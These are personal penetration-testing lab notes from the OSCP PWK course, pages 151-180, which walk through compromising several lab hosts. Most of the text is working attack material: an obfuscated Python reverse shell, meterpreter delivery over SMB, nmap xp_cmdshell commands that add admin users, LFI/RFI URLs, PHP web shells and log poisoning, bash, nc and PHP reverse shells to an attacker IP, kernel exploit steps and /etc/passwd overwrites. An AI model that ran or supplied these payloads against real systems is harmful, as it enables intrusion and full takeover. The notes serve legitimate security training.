# OSCP PWK Labs - pages 151-180 (10.11.1.35)

> Split from `A2.PWKLabs.pdf`
> Category: `labs`
> Pages: 151-180

## Page 151

Lib
02/09/2010 05:34 AM
libs
10/26/2009 08:32 AM 39,769 LICENSE.txt
10/26/2009 06:59 AM 152,261 NEWS.txt
10/26/2009 08:25 AM 26,624 python.exe
10/26/2009 08:27 AM 27,136 pythonw.exe
10/26/2009 06:59 AM 56,189 README.txt
02/09/2010 05:34 AM
tcl
02/09/2010 05:34 AM
Tools
10/26/2009 08:23 AM 49,664 w9xpopen.exe
7 File(s) 351,864 bytes
9 Dir(s) 1,860,354,048 bytes fr




C:\Python26\be.py
Commands to run :

C:\Python27\python.exe -c "(lambda __y, __g, __contextlib: [[[[[[[(s.connect(('10.11.0.37', 4444)),
[[[(s2p_thread.start(), [[(p2s_thread.start(), (lambda __out: (lambda __ctx: [__ctx.__enter__(),
__ctx.__exit__(None, None, None), __out[0](lambda: None)][2])(__contextlib.nested(type('except',
(), {'__enter__': lambda self: None, '__exit__': lambda __self, __exctype, __value, __traceback:
__exctype is not None and (issubclass(__exctype, KeyboardInterrupt) and [True for __out[0] in
[((s.close(), lambda after: after())[1])]][0])})(), type('try', (), {'__enter__': lambda self: None,
'__exit__': lambda __self, __exctype, __value, __traceback: [False for __out[0] in [((p.wait(), (lambda
__after: __after()))[1])]][0]})())))([None]))[1] for p2s_thread.daemon in [(True)]][0] for
__g['p2s_thread'] in [(threading.Thread(target=p2s, args=[s, p]))]][0])[1] for s2p_thread.daemon in
[(True)]][0] for __g['s2p_thread'] in [(threading.Thread(target=s2p, args=[s, p]))]][0] for __g['p'] in
[(subprocess.Popen(['\\windows\\system32\\cmd.exe'], stdout=subprocess.PIPE,
stderr=subprocess.STDOUT, stdin=subprocess.PIPE))]][0])[1] for __g['s'] in
[(socket.socket(socket.AF_INET, socket.SOCK_STREAM))]][0] for __g['p2s'], p2s.__name__ in
[(lambda s, p: (lambda __l: [(lambda __after: __y(lambda __this: lambda:
(__l['s'].send(__l['p'].stdout.read(1)), __this())[1] if True else __after())())(lambda: None) for __l['s'],
__l['p'] in [(s, p)]][0])({}), 'p2s')]][0] for __g['s2p'], s2p.__name__ in [(lambda s, p: (lambda __l:
[(lambda __after: __y(lambda __this: lambda: [(lambda __after: (__l['p'].stdin.write(__l['data']),
__after())[1] if (len(__l['data']) > 0) else __after())(lambda: __this()) for __l['data'] in
[(__l['s'].recv(1024))]][0] if True else __after())())(lambda: None) for __l['s'], __l['p'] in [(s, p)]][0])({}),
's2p')]][0] for __g['os'] in [(__import__('os', __g, __g))]][0] for __g['socket'] in [(__import__('socket',
__g, __g))]][0] for __g['subprocess'] in [(__import__('subprocess', __g, __g))]][0] for __g['threading']
in [(__import__('threading', __g, __g))]][0])((lambda f: (lambda x: x(x))(lambda y: f(lambda: y(y)()))),
globals(), __import__('contextlib'))"

## Page 152

Check all the programfiles installed files, try to get a FTP and maybe it would work.


Check the firewall

Smbclient : smbclient //10.11.1.31/wwwroot -I 10.11.1.31 -N




Step by step of Ralpeh
30 March 2018
18:06


Ran NMAP got the list of ports then used NIKTO and dirb to get a list of
directories and tried the _VTI_

The use of the num4linux. Nmap smb showed that there was a smb
anonymous login

//smb commands
//To connect
smbclient //10.11.1.31/wwwroot -I 10.11.1.31 -N


//To list the shares on smb


smbclient -L //10.11.1.31/wwwroot -I 10.11.1.31 -N



//non interactive shell to interactive …

Using the "ping.py" I got a shell via browsing to my smbserver that I started

http://10.11.1.31/_vti_pingit/pingit.html

 so started a smbserver on my machine then put the meterpeter shell.exe on
the smb server folder and then connected to it via the windows machine

## Page 153

//windows smb to get the shell.exe . This works because when SMB is enabled
windows will connect to any SMB share as it is local so "\\IP\shell.exe --no-pass
"" this will run it without any issues and connect to it without any pass


10.11.1.31 & \\10.11.0.198\ROPNOP\shell.exe --no-pass


**started a listener on my machine on port 4444*


Once got a shell back to my machine I managed to look better and found the
log-off.asp.txt file
checked the login-off.asp.txt and managed to get the password and username
of the server
Within the /wwwroot/login-off.asp.txt
//username and password found
meterpreter > cat login-off.asp.txt
<%


function stripFilter(strWords)


stripFilter = replace(strWords, "'", "")
stripFilter = replace(stripFilter, "-", "")
stripFilter = replace(stripFilter, "&", "")
stripFilter = replace(stripFilter, "%", "")
stripFilter = replace(stripFilter, "\", "")
stripFilter = replace(stripFilter, "/", "")
stripFilter = replace(stripFilter, "|", "")
stripFilter = replace(stripFilter, ">", "")


end function


set cnn = server.createobject("ADODB.Connection")

## Page 154

cnn.open "PROVIDER=SQLOLEDB;DATA SOURCE=RALPH; User ID=sa
;PWD=poiuytrewq; DATABASE=bankdb"


myUsrName = stripFilter(request.form("txtLoginID"))
myUsrPassword = stripFilter(request.form("txtPassword"))


sSql = "SELECT * FROM tblCustomers where cust_name='" & myUsrName & "'
and cust_password='"&myUsrPassword&"'"


Set rs = Server.CreateObject("ADODB.Recordset")
rs.Open sSql, cnn, 3, 3


if rs.BOF or rs.EOF then
  Response.write "<html><title>Offensive ASP Test Page</title>"
  response.write "<br><br><center><h1>ACCESS DENIED</h1></center>" %>
  <meta http-equiv="REFRESH"content="2;url=base-login.asp"><%
else
  Response.write "Login OK"
  Response.write "<html><title>Offensive ASP Example</title>" %>
  <meta http-equiv="REFRESH" content="0;url=restricted.htm"><%


End If


rs.Close
cnn.Close


set rs = nothing
set cmd = nothing
set cnn = nothing


%>

## Page 155

Then used the username and password along with the NMAP script exploit for
server 2000 to connect to the DB and because the xp-cmdshell was enabled we
can excute commands, for next time make sure you check it via the metaspolit
to see if xp_cmd is enabled :)




Then used RDP to connect to it

## Page 156

proof ; 26b4cb0930a3e3be4da8e9d738607427



Note to behnam:

Do not give up! Remember this!! See you had to enumerate everything!! Then
have a look at the services installed, look what services it has and open the
same on your machine and connect to it get a ".exe" think of that behnam.


NMAP commands :

## Page 157

nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net localgroup administrators behnam /add" 10.11.1.31


nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net user" 10.11.1.31


# nmap -p 1433 --script ms-sql-xp-cmdshell --script-args
mssql.username=sa,mssql.password=poiuytrewq,ms-sql-xp-
cmdshell.cmd="net user behnam rooter /ADD" 10.11.1.31



To add user : net user behnam password1 /ADD
To add behnam to admin : net localgroup administrators behnam /add

The ftp.exe is in : C:\Windows\system32\ftp.exe



pain
02 April 2018
01:03


PAIN machine




<?php


// Show all information, defaults to INFO_ALL
phpinfo();


?>


The machine fails to get the reverse shell working,

Start a python web server on the machine and retrive files from there.
Target 10.11.1.35

## Page 158

Dirb found a directory https://10.11.1.35/sections.php?page=

then i used that with the uniscan LFI to exploit any LFIs


dirb https://10.11.1.35/section.php?page= /usr/share/uniscan/LFI


So i will try to exploit it for LFI or RCE

I managed to get the Password file : ATTENTION TO THE %00 WITHOUT IT WONT DISPLAY SO DO
USE IT! This is coz the nullbytes hack apply here as it is php 5.1


https://10.11.1.35/section.php?page=components/com_competitions/includes/settings/settings.ph
p?mosConfig_absolute_path=../../../../../../../../../../../../../../../../etc/passwd%00




//RCE section


I cannot upload anything so cannot do findsock bind shell. The LFI enabled me to read stuff on the
server but nothing useful, after looking it turns out to be a RCE, so I setup a webserver on my
machine and have the pain machine connect to me to grab a file. Using the basic python
simplehttpserver. It enabled me to see that the RCE was working, it is very verbose.
RCE link :


https://10.11.1.35/section.php?page=http://10.11.0.72:999/method7.php%00.0




It worked! However I could not get a php shell back! It wouldn't execute it!
Soo at this moment I know that the RCE would grab files on my machines and read them ? So what I
done was put a "info.php" so it would execute it and give me some info about it,


 <?php
// Show all information, defaults to INFO_ALL
phpinfo();
?>




After trying bunch of different reverse shell I looked at the info php again and saw that the sites has
a section about disabled functions and also when I try to run the reverse shell php it gave me an
error which is only printed if an function doesn't run, so it meant it couldn't run that function....

## Page 159

interesting therefore it must have it disabled. so went and tried bunch of php functions that were
like the "exec" command and saw non of them actually worked. So what I want was a php page to
be read so I can get a command execution done by the pain machine browsing the machine.
Check the reference section for it .


Then looked at The "php info" confirmed this and there was a bunch of functions that are disabled:


//found the disabled function in the phpinfo page




//disable_functions
base64_decode,eval,proc_open,exec,system,stream_socket_client,fsockopen,socket_create
base64_decode,eval,proc_open,exec,system,stream_socket_client,fsockopen,socket_create


Then noticed that there a file which uses "`" as way to executing shells.
So I used that to execute a command :
Backticks are executed as a shell command (`)
//method7
<?php
$output = `whoami`;
echo "<pre>$output</pre>";
?>


*********************shell time *******


Now we have a way to run commands so I tried the below it didn't work then BASH worked:


php -r '$sock=fsockopen("10.11.0.198",22);exec("/bin/sh -i <&3 >&3 2>&3");'
nc -e /bin/sh 10.11.0.198 1234
//worked
bash -i >& /dev/tcp/10.11.0.198/1234 0>&1
managed to get a reverse shell back via using the bash command one liner
https://10.11.1.35/section.php?page=http://10.11.0.198:443/method7.php%00


Couldn't get a back door coz I had no permissions by /tmp, for putting stuff in.


So basic enumeration was done then ran linuxprivcheck which gave me a top list of exploits to use
thta might be used. I started with the top recommended exploits. The kernel was vulnerable this
was obvious coz the google searched showed so many exploits :)

## Page 160

The exploit was in kernal 2.6.x on the udev

Then had a look at the exploits the below are the two :
//demo
http://linux-hacking-guide.blogspot.co.uk/2015/05/metasploitable-2-privilege-escalation.html
  http://www.madirish.net/370
//the one
https://www.exploit-db.com/exploits/8478/


***** exploit***

This actually was very hard as the exploit had to be divided into different sections and ran differently
as the GCC does not run on the pain machine.

The use of GCC had to be setup so it would compile 32 bit library in my 64 bit machine.



So the below steps is needed:

apt-get install gcc-multilib


Then compile each one in "-m32" so it means it is for a 32 bit machine, then use the file command to
see if they are all 32 bit machine or not.
On the machine u can do "uname –a" to see the architecture


NOTE:
x86_64 ==> 64-bit kernel
i686 ==> 32-bit kernel
//pain machine
bash-3.1$ uname -mrs
Linux 2.6.18-274.3.1.el5 i686
bash-3.1$




So the bash script just creates them based on the source file as well, so if you read the exploit, you
see that the source file is "cat" then "gcc" so I manually done that. By copying the source code in the
exploit then used the "gcc" command in the exploit to compile them all!
Once all 3 were complied they looked like the below :

## Page 161

Then I moved them all over to the pain machine using WGET and make sure you change the
permission to 777 so they can execute,

So move everything in the pain machine look at the complied and compare it with the exploit bash
script needs!!!!
READ!!


wget http://10.11.0.72:999/udev/udev


wget http://10.11.0.72:999/udev/program.o


wget http://10.11.0.72:999/udev/suid


wget http://10.11.0.72:999/udev/libno_ex.so.1.0


wget http://10.11.0.72:999/udev/8478.sh




Then run it!

./udev 546

./udev 564
./udev 563

Get the udev pid stated on the exploit

There is some files in the root folder been copied to a text file in g drive.

## Page 162

Also need to do post exploit :)


//proof




[root@pain ~]# cat proof.txt
3f7d652a3efb59d0631771f65c65ba07
[root@pain ~]#

Check the gdrive for the files




/etc/resolv.conf - works

the use of the linux version 2.6.18 for privilege esclation

the problem is that /proc/self/environ%00 is not accessiable

10.11.0.198/monster/php-reverse-shell.php

<?system('wget http://10.11.0.198/monster/php-reverse-shell.php -O shell.php');?>




root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
news:x:9:13:news:/etc/news:
uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin
gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
rpm:x:37:37::/var/lib/rpm:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin
apache:x:48:48:Apache:/var/www:/sbin/nologin

## Page 163

avahi:x:70:70:Avahi daemon:/:/sbin/nologin
mailnull:x:47:47::/var/spool/mqueue:/sbin/nologin
smmsp:x:51:51::/var/spool/mqueue:/sbin/nologin
distcache:x:94:94:Distcache:/:/sbin/nologin
nscd:x:28:28:NSCD Daemon:/:/sbin/nologin
vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
haldaemon:x:68:68:HAL daemon:/:/sbin/nologin
rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
nfsnobody:x:65534:65534:Anonymous NFS User:/var/lib/nfs:/sbin/nologin
named:x:25:25:Named:/var/named:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
dovecot:x:97:97:dovecot:/usr/libexec/dovecot:/sbin/nologin
webalizer:x:67:67:Webalizer:/var/www/usage:/sbin/nologin
squid:x:23:23::/var/spool/squid:/sbin/nologin
pcap:x:77:77::/var/arpwatch:/sbin/nologin


MORE LFI files found :

so i managed to see that this log file is readable, you cannot access apache2 coz you need to be
root!!!

but the proc sel/fd is avalible. --- we need to infect that

url https://10.11.1.35/section.php?page=/proc/self/fd/12%00 -k

infect it via burp


<?php system($_GET[‘c’]); ?>

<?php system(\$_GET['cmd']); ?>



//REF
//DRIB resultt
root@kali:~/Desktop/lab-connection# dirb https://10.11.1.35/section.php?page=
/root/Desktop/newlfi.txt

-----------------
DIRB v2.22
By The Dark Raver
-----------------

START_TIME: Sat Mar 31 21:29:00 2018
URL_BASE: https://10.11.1.35/section.php?page=
WORDLIST_FILES: /root/Desktop/newlfi.txt

-----------------

## Page 164

GENERATED WORDS: 27

---- Scanning URL: https://10.11.1.35/section.php?page= ----
+ https://10.11.1.35/section.php?page=/etc/issue%00 (CODE:200|SIZE:45)
+ https://10.11.1.35/section.php?page=/etc/passwd%00 (CODE:200|SIZE:1595)
+ https://10.11.1.35/section.php?page=/etc/group%00 (CODE:200|SIZE:621)
+ https://10.11.1.35/section.php?page=/etc/hosts%00 (CODE:200|SIZE:39)
+ https://10.11.1.35/section.php?page=/proc/version%00 (CODE:200|SIZE:149)
+ https://10.11.1.35/section.php?page=/proc/cmdline%00 (CODE:200|SIZE:33)
+ https://10.11.1.35/section.php?page=/proc/mounts%00 (CODE:200|SIZE:546)
+ https://10.11.1.35/section.php?page=/proc/net/arp%00 (CODE:200|SIZE:156)
+ https://10.11.1.35/section.php?page=/proc/net/route%00 (CODE:200|SIZE:512)
+ https://10.11.1.35/section.php?page=/proc/net/tcp%00 (CODE:200|SIZE:750)
+ https://10.11.1.35/section.php?page=/proc/net/udp%00 (CODE:200|SIZE:640)


NEW 3/418



PAIN machine




dev/tcp/10.11.0.198/9999%00




PHP


<?php


sock=fsockopen("10.0.0.1",1234);
exec("/bin/sh -i <&3 >&3 2>&3");




how pain will process our php lang ?


it does not like some functions so cannot get php-shell reverse


so i am looking for different PHP exec options :

## Page 165

contaminating log file :




<?php system($_GET['cmd']);?>


exploit.php?cmd=ls




//The PHP functions tried to get a shell back or even excute a command
check the below
/etc/php5/cgi/php.ini -




put this in a file on our machine as php or txt.
note: Nullbyte is just a way round php that will stop only executing .php file formats


//created file method1


<?php echo shell\_exec("ipconfig");?>


//try different numbers if 3 fails


<?php $sock=fsockopen("10.11.0.198",1234);exec("/bin/sh -i <&5 >&5 2>&5");




//excuecting commands on the victim machi ne
//method 2
<?php
// Return the directory listing in which the file run (Linux)
system("ls -la");
?>




// Exec()
//method3

## Page 166

The exec() function accepts a command as a parameter but does not output the result. If second
optional parameter is specified, the result will be returned as an array. Otherwise, only the last line
of the result will be shown if echoed.


<?php
// Executes, but returns nothing
exec("ls -la");
?>




// Exec() and echo = exec and show


Using echo with the exec() function, will only print the last line of the command’s output.


<?php
// Executes, returns only last line of the output
echo exec("ls -la");
?>


// EXEC () with print_r
//method 4
<?php
// Executes, returns the output in an array
exec("ls -la",$array);
print_r($array);
?>




///The shell_exec() function is similar to exec(), however, instead, it outputs the entire result as a
string.
//method5
<?php
// Executes, returns the entire output as a string
echo shell_exec(“ls -la“);
?>




///passthru()

## Page 167

The passthru() function executes a command and returns output in raw format.
//method6
<?php
// Executes, returns output in raw format
echo passsthru(“ls -la“);
?>




Backticks are exected as a shell command (`)
//method7
<?php
$output = `bash -i >& /dev/tcp/10.11.0.198/1234 0>&1`;
echo "<pre>$output</pre>";
?>




//php backdoors :
-c99
-r57
-b374




//found the disabled function in the phpinfo page


disable_functions
base64_decode,eval,proc_open,exec,system,stream_socket_client,fsockopen,socket_create
base64_decode,eval,proc_open,exec,system,stream_socket_client,fsockopen,socket_create




//shell




php -r '$sock=fsockopen("10.11.0.198",22);exec("/bin/sh -i <&3 >&3 2>&3");'

## Page 168

nc -e /bin/sh 10.11.0.198 1234




//worked
bash -i >& /dev/tcp/10.11.0.198/1234 0>&1


managed to get a reverse shell back via using the bash command one liner




https://10.11.1.35/section.php?page=http://10.11.0.198:443/method7.php%00




// get a backdoor in using c99.php


cannot wget it coz i dont have permissions maybe /tmp ?


enumerate services ,
linux privilege escalation enumeration




use exploit suggestor :


https://raw.githubusercontent.com/mzet-/linux-exploit-suggester/master/linux-exploit-suggester.sh




the OS is vulnerable to CentOS release 5 final , check the kenral and the OS number that might be
vuln to exploit


use that fancy gcc function




wget http://10.11.0.72:443/linux-exploit-suggester.sh




bash-3.1$ uname -mrs
Linux 2.6.18-274.3.1.el5 i686

## Page 169

bash-3.1$




the kenernal really seems to be effected with few exploits :


xploits/9545/




info :


inux kernel versions from 2.4.4 to 2.4.37.4, and from 2.6.0 to 2.6.30.4
* are vulnerable.




*****
something about VMroot ?? check it out




5.3 is vulnerable to nullbyte




Pain hack
06 April 2018
18:00




Lefturn
09 April 2018
23:26


Managed to get a shell back via a bad configuration in the application


https://www.exploit-db.com/exploits/43853/


Use either of the pythons on port 22

python -c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("10.0.0.1",1

## Page 170

234));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1); os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-
i"]);'


-c 'import
socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("<YOURIP>
",<YOURLISTENINGPORT>));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);
os.dup2(s.fileno(),2);p=subprocess.call(["/bin/sh","-i"]);'


python -m SimpleHTTPServer 22


This will give you very limited shell, the below allows u to write too :

/var/tmp

So now to get privieldge escaltion you must think out the box any limitation there are ways round it,
do not give in!

Check the password file for the mysql ?

Mysql : look for the current version of it and see what one is using.


Take the ssh private key and connect ?


The results of the linxuprivildge escalation maybe run other scripts :

*] ENUMERATING INSTALLED LANGUAGES/TOOLS FOR SPLOIT BUILDING...

[+] Installed Tools
  /usr/bin/awk
  /usr/bin/perl
  /usr/bin/python
  /usr/bin/vi
  /usr/bin/vim
  /usr/bin/find
  /usr/bin/wget

[+] Related Shell Escape Sequences...

  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  vi-->     :!bash
  vi-->     :set shell=/bin/bash:shell
  awk-->       awk 'BEGIN {system("/bin/bash")}'
  find-->      find / -exec /usr/bin/awk 'BEGIN {system("/bin/bash")}' \;
  perl-->      perl -e 'exec "/bin/bash";'

## Page 171

[*] FINDING RELEVENT PRIVILEGE ESCALATION EXPLOITS...

  Note: Exploits relying on a compile/scripting language not detected on this system are marked
with a '**' but should still be tested!

  The following exploits are ranked higher in probability of success because this script detected a
related running process, OS, or mounted file system
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**

  The following exploits are applicable to this kernel version and should be investigated as well
  - Kernel ia32syscall Emulation Privilege Escalation || http://www.exploit-db.com/exploits/15023
|| Language=c**
  - Sendpage Local Privilege Escalation || http://www.exploit-db.com/exploits/19933 ||
Language=ruby**
  - CAP_SYS_ADMIN to Root Exploit 2 (32 and 64-bit) || http://www.exploit-db.com/exploits/15944
|| Language=c**
  - CAP_SYS_ADMIN to root Exploit || http://www.exploit-db.com/exploits/15916 || Language=c**
  - MySQL 4.x/5.0 User-Defined Function Local Privilege Escalation Exploit || http://www.exploit-
db.com/exploits/1518 || Language=c**
  - open-time Capability file_ns_capable() Privilege Escalation || http://www.exploit-
db.com/exploits/25450 || Language=c**
  - open-time Capability file_ns_capable() - Privilege Escalation Vulnerability || http://www.exploit-
db.com/exploits/25307 || Language=c**

Finished

Check the privliedge ecaltion file :)




chmod 777 text.txt
sh-4.2$ ls -lah
ls -lah
total 4.0K
drwxrwxrwt 3 root root        80 Apr 10 18:06 .
drwxr-xr-x 19 root root 3.1K May 7 2016 ..
drwxrwx--- 2 apache apache 40 Apr 10 18:06 a
-rwxrwxrwx 1 apache apache 5 Apr 10 18:06 text.txt
sh-4.2$ ls- lah
ls- lah
sh: ls-: command not found
sh-4.2$ ls -lah
ls -lah
total 4.0K
drwxrwxrwt 3 root root        80 Apr 10 18:06 .

## Page 172

drwxr-xr-x 19 root root 3.1K May 7 2016 ..
drwxrwx--- 2 apache apache 40 Apr 10 18:06 a
-rwxrwxrwx 1 apache apache 5 Apr 10 18:06 text.txt
sh-4.2$ pwd
pwd
/dev/shm
sh-4.2$



So check the /dev/shm and how you can execute

The privilege escalation script doesn’t check for the below things :


/etc/init.d/* scripts are readable
X11 trusts, apache passwd files, mysql trusts?



Done ::


ls
Cron.sh
cgi-bin
fcgi-bin
otrs.CheckModules.pl
otrs.CheckSum.pl
otrs.Console.pl
otrs.Daemon.pl
otrs.PostMaster.pl
otrs.SetPermissions.pl

cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
avahi-autoipd:x:170:170:Avahi IPv4LL Stack:/var/lib/avahi-autoipd:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin

## Page 173

polkitd:x:999:998:User for polkitd:/:/sbin/nologin
tss:x:59:59:Account used by the trousers package to sandbox the tcsd
daemon:/dev/null:/sbin/nologin
postfix:x:89:89::/var/spool/postfix:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
jerry:x:1003:1003:jerry:/var/jerry:/bin/bash
systemd-bus-proxy:x:998:996:systemd Bus Proxy:/:/sbin/nologin
systemd-network:x:997:995:systemd Network Management:/:/sbin/nologin
apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
mysql:x:27:27:MariaDB Server:/var/lib/mysql:/sbin/nologin
otrs:x:1004:1004:OTRS user:/opt/otrs/:/bin/bash
nginx:x:996:993:Nginx web server:/var/lib/nginx:/sbin/nologin


echo apache:x:0:0:root:/root:/bin/bash >>
etc^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?^?
^? w^?aeawea aaa r

ls
Cron.sh
cgi-bin
etc
fcgi-bin
otrs.CheckModules.pl
otrs.CheckSum.pl
otrs.Console.pl
otrs.Daemon.pl
otrs.PostMaster.pl
otrs.SetPermissions.pl

echo apache:x:0:0:root:/root:/bin/bash >> /etc/passwd

cat /etc/passwd
root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
avahi-autoipd:x:170:170:Avahi IPv4LL Stack:/var/lib/avahi-autoipd:/sbin/nologin
dbus:x:81:81:System message bus:/:/sbin/nologin
polkitd:x:999:998:User for polkitd:/:/sbin/nologin
tss:x:59:59:Account used by the trousers package to sandbox the tcsd
daemon:/dev/null:/sbin/nologin

## Page 174

postfix:x:89:89::/var/spool/postfix:/sbin/nologin
sshd:x:74:74:Privilege-separated SSH:/var/empty/sshd:/sbin/nologin
jerry:x:1003:1003:jerry:/var/jerry:/bin/bash
systemd-bus-proxy:x:998:996:systemd Bus Proxy:/:/sbin/nologin
systemd-network:x:997:995:systemd Network Management:/:/sbin/nologin
apache:x:48:48:Apache:/usr/share/httpd:/sbin/nologin
mysql:x:27:27:MariaDB Server:/var/lib/mysql:/sbin/nologin
otrs:x:1004:1004:OTRS user:/opt/otrs/:/bin/bash
nginx:x:996:993:Nginx web server:/var/lib/nginx:/sbin/nologin
apache:x:0:0:root:/root:/bin/bash

whoami
apache
id
uid=48(apache) gid=48(apache) groups=48(apache)

echo root::0:0:root:/root:/bin/bash > /etc/passwd
su
id
uid=0(root) gid=0(root) groups=0(root)

cd /root
ls
anaconda-ks.cfg
httpd_shm.mod
httpd_shm.pp
httpd_shm.te
proof.txt
cat proof.txt
1dcca23355272056f04fe8bf20edfce0

ls
anaconda-ks.cfg
httpd_shm.mod
httpd_shm.pp
httpd_shm.te
proof.txt
cat httpd_shm.mod
  | SE Linux Module
httpd_shm11.0@shm    associate unix_read
unix_writeobject_r@@@@@httpd_t

@unconfined_t@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@@shmobject_rht
tpd_t
                                          unconfined_t


proof.txt
1dcca23355272056f04fe8bf20edfce0

## Page 175

cd /root
ls
anaconda-ks.cfg
httpd_shm.mod
httpd_shm.pp
httpd_shm.te
proof.txt

mdf^?5sum proof.txt
bash: line 65: $'mdf\1775sum': command not found
md5sum proof.txt
ba2c374ab80ef9eb7c6bcc866197f127 proof.txt

cat proof.txt
1dcca23355272056f04fe8bf20edfce0



The use of linuxpriviledge escalation was used to scan the local machine, I have used the linux-local-
enum.sh & linuxprivchecker.py to audit the machine and found the below.
Which showed the below and World write was set for /etc/passwd so you can over write it with the
below :

The below will add root and no password so you can just "su" and become root, the proof is above
this.

echo apache:x:0:0:root:/root:/bin/bash >> /etc/passwd


cat proof.txt
1dcca23355272056f04fe8bf20edfce0



############################################
  Checking if anyone except root can change /etc/passwd
WARNING: /etc/passwd is a critical config file. The group root can write to /etc/passwd
WARNING: /etc/passwd is a critical config file. World write is set for /etc/passwd
  Checking if anyone except root can change /etc/group
  Checking if anyone except root can change /etc/inittab
  Checking if anyone except root can change /etc/fstab
  Checking if anyone except root can change /etc/profile
  Checking if anyone except root can change /etc/sudoers
  Checking if anyone except root can change /etc/shadow



Check this out as there is a user called willy

## Page 176

Just type:
echo root::0:0:root:/root:/bin/bash > /etc/passwd
su
and you are root.

From <https://security.stackexchange.com/questions/151700/privilege-escalation-using-passwd-
file?utm_medium=organic&utm_source=google_rich_qa&utm_campaign=google_rich_qa>




Privilege
10 April 2018
00:07



GETTING FILESYSTEM INFO...

[+] Mount results
  /dev/mapper/centos-root on / type xfs (rw,relatime,attr2,inode64,noquota)
  devtmpfs on /dev type devtmpfs (rw,nosuid,size=498384k,nr_inodes=124596,mode=755)
  tmpfs on /dev/shm type tmpfs (rw,nosuid,nodev)
  devpts on /dev/pts type devpts (rw,nosuid,noexec,relatime,gid=5,mode=620,ptmxmode=000)
  hugetlbfs on /dev/hugepages type hugetlbfs (rw,relatime)
  mqueue on /dev/mqueue type mqueue (rw,relatime)
  proc on /proc type proc (rw,nosuid,nodev,noexec,relatime)
  systemd-1 on /proc/sys/fs/binfmt_misc type autofs
(rw,relatime,fd=25,pgrp=1,timeout=300,minproto=5,maxproto=5,direct)
  sysfs on /sys type sysfs (rw,nosuid,nodev,noexec,relatime)
  securityfs on /sys/kernel/security type securityfs (rw,nosuid,nodev,noexec,relatime)
  tmpfs on /sys/fs/cgroup type tmpfs (ro,nosuid,nodev,noexec,mode=755)
  cgroup on /sys/fs/cgroup/systemd type cgroup
(rw,nosuid,nodev,noexec,relatime,xattr,release_agent=/usr/lib/systemd/systemd-cgroups-
agent,name=systemd)
  cgroup on /sys/fs/cgroup/cpu,cpuacct type cgroup
(rw,nosuid,nodev,noexec,relatime,cpuacct,cpu)
  cgroup on /sys/fs/cgroup/memory type cgroup (rw,nosuid,nodev,noexec,relatime,memory)
  cgroup on /sys/fs/cgroup/net_cls type cgroup (rw,nosuid,nodev,noexec,relatime,net_cls)
  cgroup on /sys/fs/cgroup/freezer type cgroup (rw,nosuid,nodev,noexec,relatime,freezer)
  cgroup on /sys/fs/cgroup/hugetlb type cgroup (rw,nosuid,nodev,noexec,relatime,hugetlb)
  cgroup on /sys/fs/cgroup/cpuset type cgroup (rw,nosuid,nodev,noexec,relatime,cpuset)
  cgroup on /sys/fs/cgroup/devices type cgroup (rw,nosuid,nodev,noexec,relatime,devices)
